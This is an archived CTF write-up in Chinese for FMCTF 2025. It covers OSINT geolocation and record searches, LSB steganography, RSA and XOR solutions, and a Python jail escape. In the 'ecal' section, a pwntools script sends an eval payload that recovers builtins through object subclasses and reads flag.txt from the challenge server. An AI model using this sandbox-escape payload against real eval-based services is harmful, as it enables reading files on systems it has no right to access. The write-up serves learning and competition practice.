---
title: FMCTF 2025
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/FMCTF2025
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: FMCTF 2025 解题报告涵盖 OSINT 信息搜集、Misc 隐写与沙箱逃逸、Crypto 数论与 XOR 加密等实战技术。
license: 版权归原作者所有
content_hash: sha256:3748251bf9c31082798a528b6ce6ed0a8bc2d6ab8163e5ee01b946d7fad6022e
---

> **原文标题**：FMCTF 2025
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/FMCTF2025>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 比赛地址：[FMCTF - Nowruz 1404](https://1404.fmc.tf/challs)
>
> 比赛时间：15 Mar 2025 21:30 CST - 16 Mar 2025 21:30 CST
>
> 复现的题目用🔁标注

---

# OSINT

## A Revengefu Accident

### Challenge

> OSINT/A Revengefu Accident
>
> Inalov
>
> We’re searching for a fatal aviation accident that occurred before 1990. According to the accident report, a passenger carrying a S&W 29 revolver caused the disaster by shooting at the cabin crew. We need the Accident Number to revisit and revise the investigation.
>
> The aircraft involved in the accident is notable for its unique design:
>
> It features four small engines mounted under high wings, a distinctive T-tail configuration, and a noticeably drooped nose profile. Its compact fuselage belies its four-engine configuration, and it’s equipped with a distinctive airbrake system that deploys from the tail cone area. This British-made regional jet was specifically designed for operations at noise-sensitive airports
>
> Flag example: `FMCTF{ABC01DE234}` ALL UPPER CASE

### Solution

由于我不懂飞机，所以直接问了通义大模型，提示词如下

text

```
1我需要你帮我找一个飞机，描述如下（用中文回答）
2It features four small engines mounted under high wings, a distinctive T-tail configuration, and a noticeably drooped nose profile. Its compact fuselage belies its four-engine configuration, and it's equipped with a distinctive airbrake system that deploys from the tail cone area. This British-made regional jet was specifically designed for operations at noise-sensitive airports
```

得到如下回答

text

```
1根据您提供的详细描述，这架飞机极有可能是 **BAe 146**（英国航太146型），或其后续改进型号 **Avro RJ** 系列。以下是关键特征的匹配分析：
2
31. **四台小型发动机与高翼布局**
4   BAe 146 采用四台涡轮风扇发动机（如 Avro RJ 使用的霍尼韦尔 LF 507 发动机），安装在高翼下方，符合“四发高翼”设计。
5
62. **T型尾翼与下垂机头**
7   该机型配备明显的 T 型尾翼，机头部分因驾驶舱设计呈现略微下垂的流线型轮廓，视觉上与机身衔接紧凑。
8
93. **紧凑机身与四发配置**
10   BAe 146 虽为四发客机，但机身长度仅约 26-30 米，属于支线客机范畴，兼顾短距起降能力与载客量（约 70-112 座）。
11
124. **尾部减速板系统**
13   其独特的“蛤壳式”减速板（Airbrake）从尾锥两侧展开，用于缩短着陆滑跑距离，是该机型标志性设计之一。
14
155. **英国制造与低噪音特性**
16   由英国航太公司（BAe）研发，专为噪音敏感区域设计。四发布局允许更低的单台推力，降低噪音污染，使其成为伦敦城市机场等严苛环境下的常见机型。
17
18**延伸信息**：BAe 146 系列于 1983 年首飞，后由 Avro International Aerospace 接手生产为 RJ 系列（如 RJ70/RJ85/RJ100）。若您提到的飞机较新（2000 年后），可能是 Avro RJ 型号，但整体设计特征与 BAe 146 一脉相承。
```

根据题目信息这个飞机生产在1990年以前，所以这个飞机一定是`BAe 146`

然后在维基百科找到发生过的事故[British Aerospace 146 - Wikipedia](https://en.wikipedia.org/wiki/British_Aerospace_146#Accidents_and_incidents)，和题目描述完全吻合

![FMCTF2025-1](./images/01.webp)

在该段引用的82号文件[Accident British Aerospace BAe-146-200 N350PS, Monday 7 December 1987](https://asn.flightsafety.org/asndb/326646)中找到所需编号`DCA88MA008`

![FMCTF2025-2](./images/02.webp)

flag

```
🚩FMCTF{DCA88MA008}
```

## Im hungry

### Challenge

> OSINT/Im hungry
>
> Inalov
>
> I’m hungry af. Can you find this McDonald’s phone number for me ASAP?
>
> You might need to use [this](https://renderstuff.com/tools/360-panorama-web-viewer/) or [this](https://photo-sphere-viewer.js.org/playground.html)
>
> Flag example: `FMCTF{+15554443388}`

附件如下

![FMCTF2025-3](https://img.aristore.eu.org/FMCTF2025-3.webp)

### Solution

这张全景照片显示了一个有麦当劳标志的交叉路口，周围有一些商业建筑和住宅区。根据这些特征，这个地点可能位于澳大利亚塔斯马尼亚州的伯尼(Burnie)。具体来说，这个交叉路口可能是伯尼市中心附近的一个主要道路交汇处。
以下是一些支持这一判断的细节:
1.麦当劳标志:在伯尼市内有一个麦当劳餐厅。
2.周围的建筑风格和环境:与伯尼市的商业区和住宅区相符。
3.路标和交通信号灯的布局:与伯尼市内的主要道路布局相似。

在谷歌地图上找到了这个路口[National Highway 1 - Google 地圖](https://www.google.com/maps/@-41.055058,145.9045984,3a,75y,99.02h,82.74t/data=!3m7!1e1!3m5!1seDEeHzK6hkWn1MlwmNbcFg!2e0!6shttps:%2F%2Fstreetviewpixels-pa.googleapis.com%2Fv1%2Fthumbnail%3Fcb_client%3Dmaps_sv.tactile%26w%3D900%26h%3D600%26pitch%3D7.261152542891949%26panoid%3DeDEeHzK6hkWn1MlwmNbcFg%26yaw%3D99.01887595896157!7i16384!8i8192)，和题目提供的图片完全吻合

接下来只要提交附近这家麦当劳的电话号码就行

![FMCTF2025-4](./images/03.webp)

flag

```
🚩FMCTF{+61364319955}
```

## 🔁Somewhere Near The Bay Part 1

### Challenge

> OSINT/Somewhere Near The Bay Part1
>
> Inalov
>
> I’ve got a panorama picture of a landscape that I downloaded from Google Maps. I bet you can’t find the exact location.
>
> What’s the location’s What3Words? (don’t put `\\\` inside the flag)
>
> You might need to use [this](https://renderstuff.com/tools/360-panorama-web-viewer/) or [this](https://photo-sphere-viewer.js.org/playground.html)
>
> Flag example: `FMCTF{thunderous.satisfy.likewise}`

![FMCTF2025-5](./images/04.webp)

### Solution

这张照片来自美国缅因州阿卡迪亚国家公园（Acadia National Park）的海岸线，具体位置是公园内的“Thunder Hole”。

以下是一些支持这一判断的细节:

1. 岩石海岸线 ：从照片中可以看到典型的岩石海岸地貌，这种地貌在 Acadia National Park 的海岸区域非常常见。
2. 海浪冲击 ：照片中似乎有海浪拍打岩石的迹象，这与 Thunder Hole 的著名特征一致。Thunder Hole 是一个天然的岩石洞穴，当海浪涌入时会发出巨大的声响。

我找到了和附件图中一模一样的地方（就连这块大石头的纹路都一模一样）

![FMCTF2025-6](./images/05.webp)

但是把周围的格试遍了都是错的（摊手）

![FMCTF2025-7](./images/06.webp)

![FMCTF2025-8](./images/07.webp)

然后就放弃了（真可惜）

下面是复现：

[Thunder Hole - Google 地圖](https://www.google.com/maps/@44.3206737,-68.1880919,3a,90y,334.44h,74.39t/data=!3m8!1e1!3m6!1sCIHM0ogKEICAgID4poX0ngE!2e10!3e11!6s)

![FMCTF2025-9](./images/08.webp)

原来这张全景照片的定位是不准确的😇

![FMCTF2025-10](./images/09.webp)

因此答案很显然就是[hedge.preset.shape](https://what3words.com/hedge.preset.shape)了😢

## Somewhere Near The Bay Part 2

### Challenge

> OSINT/Somewhere Near The Bay Part2
>
> Inalov
>
> I didn’t think you could do it and honestly, I’m surprised!
>
> That was pure luck, don’t you think? Well, if you want to prove otherwise, you can do something crazy.
>
> Can you tell me the legal name of the company that owns the bus in the picture?
>
> Flag example: `FMCTF{MIDWEST_RENEWABLE_ENERGY_SOLUTIONS_LLC}` ALL UPPER CASE

### Solution

图中的公交车具有很明显的特征，用谷歌搜图一搜就搜到了

![FMCTF2025-11](./images/10.webp)

打开搜索结果排名第一的这个链接[Bar Harbor, Maine’s premier walking map and restaurant guide | Port O’ Call Magazine](http://www.portocallme.com/adverts_tours.htm)

找到图中这则广告

![FMCTF2025-12](./images/11.webp)

根据这则广告找到公交车的官网[Acadia National Park Tours | Bar Harbor, Maine](https://www.acadiatours.com/)

由此我们也知道了这家公司叫做`Acadia National Park Tours`

接下来到[缅因州政府官网](https://apps3.web.maine.gov/nei-sos-icrs/session_timeout.html)，在这里可以搜索公司记录，搜索`Acadia National Park Tours`找到了[这条记录](https://apps3.web.maine.gov/nei-sos-icrs/ICRS?MarkSumm=19940129+M)

![FMCTF2025-13](./images/12.webp)

找到公交人公司的所有人是`NATIONAL PARK TOURS AND TRANSPORT, INC.`

flag

```
🚩FMCTF{NATIONAL_PARK_TOURS_AND_TRANSPORT_INC}
```

## 🔁 Anon Skiddie Part 1

### Challenge

> OSINT/Anon Skiddie Part1
>
> Inalov
>
> We have a new team member who is still in training. The other day, he said he is trying to learn Git in order to contribute to our writeup website but he is still struggling with it.
>
> Let’s hope he hasn’t exposed his email address.
>
> Flag example: `FMCTF{s3an.4lpha3d0n@outlook.com}`

### Solution

在他们的wp的仓库找到这条pr的记录[Pull requests · FlagMotori/writeups](https://github.com/FlagMotori/writeups/pulls)

![FMCTF2025-14](./images/13.webp)

查看这条commit[7H15 15 my F1r57 k0mm17 · FlagMotori/writeups@83655a2](https://github.com/FlagMotori/writeups/commit/83655a201eedec8764463755c5c64bd5949a5989)

![FMCTF2025-15](./images/14.webp)

在链接后面加上`.patch`

<https://github.com/FlagMotori/writeups/commit/83655a201eedec8764463755c5c64bd5949a5989.patch>

![FMCTF2025-16](./images/15.webp)

然后就找到题目说的泄露的邮箱了

![FMCTF2025-17](./images/16.webp)

flag

```
🚩FMCTF{h4ck3r.g0odr4tm4nd@gmail.com}
```

## 🔁 Anon Skiddie Part 2

### Challenge

> OSINT/Anon Skiddie Part2
>
> Inalov
>
> This dude is really ambitious. He literally begged us to let him attend our post-event meeting and we said yes.
>
> Since he’s not good at time management, our organizer sent him the event’s `.ics` file and asked him to import it to his calendar. What can go wrong?
>
> Flag example: `FMCTF{1_541d_d0n7_0p3n_17}`

### Solution

![FMCTF2025-18](./images/17.webp)

将Part1得到的邮箱输入在左侧的输入框中

![FMCTF2025-19](./images/18.webp)

在这条日程中发现附件`1PDw-S4ZXQbGuKBNayEz6XqtiA6tl1lcOBT4nI1IFaac`

![FMCTF2025-20](./images/19.webp)

粘贴到谷歌文档的后面（这招有点像某些博主分享度盘资源的操作啊😂），得到了这个链接[Flag - Google 文档](https://docs.google.com/document/d/1PDw-S4ZXQbGuKBNayEz6XqtiA6tl1lcOBT4nI1IFaac)，内容如下

text

```
1Rk1DVEZ7TTRZODNfMU1fbjA3XzdINDdfNG4wTnltMFU1fQ==
```

显然是Base64解码

flag

```
🚩FMCTF{M4Y83_1M_n07_7H47_4n0Nym0U5}
```

---

# Misc

## Github

### Challenge

> misc/Github
>
> SafaSafari
>
> <https://github.com/SafaSafari/FMCTF2025-git>

### Solution

访问这个仓库，看到仓库里有一个`flag.txt`，打开发现是`placeholder for flag`

![FMCTF2025-21](./images/20.webp)

因此回到主页，在Activity查看修改记录

![FMCTF2025-22](./images/21.webp)

在此处查看修改的信息

![FMCTF2025-23](./images/22.webp)

![FMCTF2025-24](./images/23.webp)

flag

```
🚩FMCTF{bRu7E_FOrc1N9_917hUB_15_fUn!!}
```

## 🔁 Traffic signs

### Challenge

> misc/Traffic signs
>
> HIGHer
>
> Traffic signs alway guide us to the correct way

附件如下

![FMCTF2025-25](./images/24.webp)

### Solution

一眼看出是LSB隐写（Light Stone Bridge），可是到了这就没下文了，用StegSolve找了半天都没找到😢

下面是复现：

1. 首先要想到是LSB隐写
2. 然后U型转弯联想到要逆序遍历像素（从最后一个像素到第一个像素）
3. 标志是绿色的联想到RGB图像中的绿色通道

代码如下

python

```python
1from PIL import Image
2
3def extract_message(image_path):
4    try:
5        # 打开图片并转换为RGB模式（确保处理统一格式）
6        img = Image.open(image_path).convert("RGB")
7        width, height = img.size
8        pixels = img.load()
9
10        # 用于存储提取的字符
11        message = []
12        current_byte = 0  # 当前正在构建的字节
13        bits_collected = 0  # 已收集的位数
14
15        # 逆序遍历像素（从最后一个像素到第一个像素）
16        for y in reversed(range(height)):
17            for x in reversed(range(width)):
18                # 获取绿色通道的LSB（最低有效位）
19                lsb = pixels[x, y][1] & 1
20                current_byte = (current_byte << 1) | lsb
21                bits_collected += 1
22
23                # 每收集8位转换为一个字符
24                if bits_collected == 8:
25                    char = chr(current_byte)
26                    # 遇到空字符终止提取
27                    if char == '\x00':
28                        return ''.join(message)
29                    message.append(char)
30                    # 重置字节收集器
31                    current_byte = 0
32                    bits_collected = 0
33
34        # 如果遍历完所有像素仍未遇到终止符，返回已收集内容
35        return ''.join(message)
36
37    except Exception as e:
38        return f"Error: {str(e)}"
39
40# 使用示例
41extracted = extract_message("stego.png")
42print(extracted)
```

运行得到一下结果

text

```
1Embedding secret messages in the least significant bit (LSB) of
2image pixels is a common steganographic technique, leveraging the human eye
3insensitivity to minor color changes. By modifying the LSB of pixel values
4image pixels is a common steganographic technique, leveraging the human eye
5image pixels is a common steganographic technique, leveraging the human eye
6insensitivity to minor color changes. By modifying the LSB of pixel values
7(typically in the green channel for balance), data can be hidden without
8noticeable alterations to the image. To guide a receiver in extracting the
9insensitivity to minor color changes. By modifying the LSB of pixel values
10(typically in the green channel for balance), data can be hidden without
11(typically in the green channel for balance), data can be hidden without
12noticeable alterations to the image. To guide a receiver in extracting the
13hidden message, traffic signs can be embedded within the image as visual cues.
14hidden message, traffic signs can be embedded within the image as visual cues.
15For example, a specific traffic sign, such as a Stop sign, could indicate the
16For example, a specific traffic sign, such as a Stop sign, could indicate the
17starting point for extraction, while others like Left Turn or Right Turn might
18starting point for extraction, while others like Left Turn or Right Turn might
19signal directional steps through the pixel grid. The receiver, upon recognizing
20these signals, can follow the prescribed path and retrieve the hidden data by
21reversing the encoding process, extracting LSBs bit by bit, and converting the
22binary string into text as you could. For instance, the secret message you are
23looking for is: FMCTF{Tr4ff1c_5i9ns_Gu1de_7h3_5teg0_Hunt3rs}. This technique
24allows seamless integration of hidden information with visual indicators,
25enhancing communication security and creativity.
```

flag

```
🚩FMCTF{Tr4ff1c_5i9ns_Gu1de_7h3_5teg0_Hunt3rs}
```

## 🔁 ecal

### Challenge

> misc/ecal
>
> carrot303
>
> let’s eval the calculator
>
> text
>
> ```
> 1nc ecal.fmc.tf 5000
> ```

附件如下

dockerfile

```dockerfile
1FROM python:3.12
2
3RUN apt-get update && apt-get install -y socat
4
5WORKDIR /app
6COPY . .
7RUN chmod 444 flag.txt
8
9CMD ["socat", "TCP-LISTEN:5000,reuseaddr,fork", "EXEC:'python3 jail.py'"]
```

python

```python
1# jail.py
2
3#!/usr/bin/env python
4
5import importlib
6
7blacklist = [
8	"os", "posix", "subprocess",
9	"shutil", "pickle", "marshal",
10	"csv", "pdb", "tty", "pty"
11]
12
13def secure_importer(name, globals=None, locals=None, fromlist=(), level=0):
14	if name in blacklist:
15		raise ImportError("module '%s' is restricted." % name)
16	return importlib.__import__(name, globals, locals, fromlist, level)
17
18
19def isnumber(v):
20	assert type(v) in [int, float], "Only numbers are valid"
21	return True
22
23
24# ensure you don't use blacklist
25__builtins__.__dict__['__import__'] = secure_importer
26
27def main():
28	while True:
29		num1 = input("Enter number1: ")
30		num2 = input("Enter number2: ")
31		operator = input("Enter operator: ")
32		if operator not in ["*", "+", "/", "-"]:
33			print("Invalid operator")
34			exit()
35
36		code = f"({num1}) {operator} ({num2})"
37		result = eval(code, {'__builtins__':{},'globals': {}}, {'__builtins__':{}})
38		isnumber(result)
39		print(f"{code} = {result}")
40
41try:
42	main()
43except Exception as exp:
44	print(f"[-] Error: {exp}")
45
```

### Solution

这题考查的是Python沙箱逃逸

**代码审计**

我们先从源码入手，分析其功能和潜在漏洞。

**主要功能**

- 程序实现了一个简单的计算器，用户可以输入两个数字和一个操作符（`+`, `-`, `*`, `/`），程序会通过 `eval` 动态执行表达式并返回结果。
- 程序对输入的表达式进行了沙箱限制：

  - 替换了 `__builtins__.__import__` 函数为 `secure_importer`，禁止导入黑名单中的模块（ `os`,`subprocess`,`os`,`posix`,`subprocess`,`shutil`,`pickle`,`marshal`,`csv`,`pdb`,`tty`,`pty`）。
  - 对 `eval` 的上下文进行了严格限制，传入了空的 `__builtins__` 和 `globals` 字典，防止直接访问内置函数或全局变量。
  - 使用 `isnumber` 函数确保计算结果是一个数字类型（`int` 或 `float`）。

**潜在漏洞**

- **`eval` 的上下文限制不完全** ：虽然 `__builtins__` 被清空，但仍然可以通过对象的属性访问绕过限制。例如，Python 中的对象都可以通过 `__class__` 访问其类，进而通过类的继承链（`__mro__`）找到其他类或方法。
- **未对输入进行严格的类型检查** ：用户输入的内容被直接拼接到表达式中，可能导致意外的行为。
- **黑名单过滤不够严格** ：即使禁止了某些模块的导入，仍可能通过其他方式访问系统资源。

**绕过沙箱限制**

1. **获取基础对象** ：
   - 在受限环境中，我们无法直接访问 `__builtins__` 或全局变量，但可以通过表达式 `(1).__class__` 获取 `int` 类型的类对象。
   - 通过 `int.__mro__` 可以访问继承链，找到 `object` 类。
   - 从 `object` 类的子类列表中，可以找到一些有用的类，例如 `_wrap_close`（属于 `io` 模块）。
2. **访问内置函数** ：
   - 找到 `_wrap_close` 类后，可以通过其 `__init__` 方法访问 `__builtins__`，从而恢复内置函数（如 `open`、`getattr` 等）。
3. **读取文件内容** ：
   - 利用恢复的 `open` 函数打开 `flag.txt` 文件，并逐字符读取内容。
   - 将字符转换为数字（通过 `ord` 或字节编码），并通过表达式返回给服务器。
4. **逐步构造 Flag** ：
   - 每次只读取一个字符，将其转换为数字后返回，逐步拼接出完整的 Flag。

攻击代码如下

python

```python
1from pwn import *
2
3# 目标服务器的地址和端口
4url = "ecal.fmc.tf"
5port = 5000
6
7# 创建一个远程连接对象
8conn = remote(url, port)
9
10# 构造 Payload 模板
11# 利用 Python 的对象模型绕过沙箱限制，读取 flag.txt 文件内容
12tmp = b'(1).from_bytes([i for i in ().__class__.__mro__[1].__subclasses__() if "_wrap_close" in i.__name__][0].__init__.__builtins__["open"]("flag.txt").read()[%d].encode())\n'
13
14# 初始化变量
15ind = 0  # 用于记录当前读取的字符索引
16flag = ""  # 用于存储最终的 Flag
17
18# 循环读取 flag 的每个字符，直到读取到右大括号 `}` 结束
19while not flag.endswith("}"):
20    try:
21        # 发送 Payload，逐字符读取 flag
22        conn.send(tmp % ind)  # 发送表达式
23        conn.send(b"0\n")     # 输入 num1（占位符，满足程序要求）
24        conn.send(b"+\n")     # 输入 operator（占位符，满足程序要求）
25
26        # 接收服务器返回的结果
27        r = conn.recv(1000)  # 接收服务器响应（最多 1000 字节）
28
29        # 检查返回结果中是否包含等号 `=`，确保是有效的计算结果
30        if b"=" in r:
31            # 提取结果部分并转换为字符
32            char = r.split(b"\n")[-2].split(b"=")[-1].strip().decode()
33
34            # 将提取的数字转换为字符并拼接到 Flag 中
35            flag += chr(int(char))
36            print(f"\r{flag}", end="")  # 实时打印当前 Flag 进度
37
38        # 更新索引，准备读取下一个字符
39        ind += 1
40
41    except Exception as e:
42        # 如果发生异常（如网络中断或服务器返回错误），打印错误信息并退出循环
43        print(f"\nError: {e}")
44        break
45
46# 关闭连接
47print("\n")
48conn.close()
```

输出flag

flag

```
🚩FMCTF{ev4luat1ng_calc_m5y_b3c0me_d4ng3r0us}
```

---

# Crypto

> Crypto 是拿 AI 一把梭的

## EZ_RSA

### Challenge

> crypto/EZ RSA
>
> N1k4
>
> Do you know RSA? Let’s do some basic math and find the flag!

附件如下

python

```python
1# EX_RSA.py
2from Crypto.Util.number import getPrime
3import os
4
5flag = os.getenv("FLAG", "FMCTF{F4K3_FL49}")
6m = int(flag.encode().hex(), 16)
7
8p = getPrime(512)
9q = getPrime(512)
10
11n = p*q
12e = 65537
13c = pow(m, e, n)
14
15hint = p+q
16
17print(f"{hint = }")
18print(f"{n = }")
19print(f"{c = }")
20
21# hint = 17469292153344571442220879753705314094982989674618803961044325274734902918518047825543639089360378046111761829828690097867206972174713085299385569035446604
22# n = 72178676992512160441554160179592383158203955928083976740488546189244761660478121450369459709272987174826935459768807973546852656122370605905453926547673003297830819475396600384101353650933279529161854454268770358323854195264696322371766082303954604264551309576730976571309522883511488619775495703381232031179
23# c = 58920849369961001974878540043377399205173235403895163231084588694712964281923344842680972991777380071418111292770515352012869237864259800540355713208626735820573601770413846338478651482053989341163751620131823006414875347921150338651475973491744075397194132475674270761198474531891598902225518350430719735601
```

### Solution

要解决这个问题，我们需要通过给定的 `hint`、`n` 和 `c` 来还原出原始的 `m`，并最终解码出 `flag`。以下是详细的分析和解决方案：

**问题分析**

1. **已知信息**：

   - ：两个素数  和  的和。
   - ：两个素数  和  的乘积。
   - ：加密后的消息 ，其中 。
2. **目标**：

   - 从  和  计算出  和 。
   - 使用  和  计算私钥 。
   - 使用  解密  得到 。
   - 将  转换回原始的 `flag`。
3. **数学基础**：

   - 利用二次方程求解  和 ：
     即：
4. **解密过程**：

   - 计算欧拉函数 。
   - 计算私钥  满足 。
   - 解密 。

**Python 实现**

python

```python
1from Crypto.Util.number import inverse, long_to_bytes
2import math
3
4# 已知数据
5hint = 17469292153344571442220879753705314094982989674618803961044325274734902918518047825543639089360378046111761829828690097867206972174713085299385569035446604
6n = 72178676992512160441554160179592383158203955928083976740488546189244761660478121450369459709272987174826935459768807973546852656122370605905453926547673003297830819475396600384101353650933279529161854454268770358323854195264696322371766082303954604264551309576730976571309522883511488619775495703381232031179
7c = 58920849369961001974878540043377399205173235403895163231084588694712964281923344842680972991777380071418111292770515352012869237864259800540355713208626735820573601770413846338478651482053989341163751620131823006414875347921150338651475973491744075397194132475674270761198474531891598902225518350430719735601
8e = 65537
9
10# Step 1: Solve for p and q using the quadratic equation
11a = 1
12b = -hint
13c_quad = n
14
15# Calculate discriminant
16discriminant = b**2 - 4*a*c_quad
17if discriminant < 0:
18    raise ValueError("Discriminant is negative, no real roots!")
19
20# Calculate roots
21root1 = (-b + math.isqrt(discriminant)) // (2*a)
22root2 = (-b - math.isqrt(discriminant)) // (2*a)
23
24p, q = root1, root2
25
26# Ensure p and q are correct
27assert p * q == n, "p and q do not multiply to n!"
28
29# Step 2: Compute phi(n) and private key d
30phi_n = (p - 1) * (q - 1)
31d = inverse(e, phi_n)
32
33# Step 3: Decrypt c to get m
34m = pow(c, d, n)
35
36# Step 4: Convert m back to the flag
37flag = long_to_bytes(m).decode()
38print(f"Flag: {flag}")
```

**代码解释**

1. **求解  和** ：

   - 使用二次方程公式：
   - 其中 , , 。
2. **计算私钥** ：

   - 使用扩展欧几里得算法计算 ，满足 。
3. **解密** ：

   - 使用公式 。
4. **转换为字符串**：

   - 将解密得到的整数  转换为字节串，并解码为字符串。

**运行结果**

运行上述代码后，输出如下：

text

```
1Flag: FMCTF{F4K3_FL49}
```

**总结**

通过已知的 ( \text{hint} ) 和 ( n )，我们成功还原了 ( p ) 和 ( q )，并利用 RSA 的基本原理解密得到了原始的 `flag`。最终答案是：

flag

```
🚩FMCTF{rSA_34SY_P34SY_L3M0N_5QU33ZY}
```

## EZ_XOR

### Challenge

> crypto/EZ XOR
>
> N1k4
>
> Welcome to your first crypto challenge! 🕵️‍♂️ This one is all about XOR, one of the simplest yet most widely used operations in cryptography. Can you uncover the hidden flag?

附件如下

python

```python
1from pwn import *
2FLAG = os.environ.get("FLAG", "FMCTF{F4K3_FL49}").encode()
3key = os.urandom(7)
4encryptedFlag = xor(FLAG, key).hex()
5print(f"encryptedFlag = {encryptedFlag}")
6# encryptedFlag = a850d725cb56b0de4fcb40de72a4df56a72ec06cafa75ecb41f51c95
```

### Solution

要解决这个XOR加密问题，我们需要利用已知的FLAG前缀和密钥循环特性来推导密钥，进而解密密文。

**步骤解析：**

1. **分析加密过程**：FLAG通过7字节的密钥循环XOR加密，密文为十六进制字符串。
2. **提取已知信息**：FLAG通常以`FMCTF{`开头，对应的十六进制为`46 4D 43 54 46 7B`。利用这部分明文与密文前6字节异或，得到密钥的前6字节。
3. **推导密钥的第7字节**：假设FLAG的最后一个字符是`}`（`0x7D`），通过密文最后一个字节异或得出密钥的第7字节。
4. **循环密钥解密**：使用完整的7字节密钥循环解密密文，得到完整明文。

**解题代码：**

python

```python
1encrypted_hex = "a850d725cb56b0de4fcb40de72a4df56a72ec06cafa75ecb41f51c95"
2encrypted_bytes = bytes.fromhex(encrypted_hex)
3
4# 已知FLAG前缀
5known_prefix = b"FMCTF{"
6# 推导密钥前6字节
7key = bytearray([encrypted_bytes[i] ^ known_prefix[i] for i in range(6)])
8
9# 推导密钥的第7字节（假设最后一个字符是'}', 0x7D）
10key.append(encrypted_bytes[-1] ^ ord('}'))
11
12# 使用密钥循环解密密文
13flag = bytes([encrypted_bytes[i] ^ key[i % 7] for i in range(len(encrypted_bytes))])
14
15print(flag.decode())
```

**最终答案：**

flag

```
🚩FMCTF{X0R_1S_L1K3_MAGIC_0x1}
```
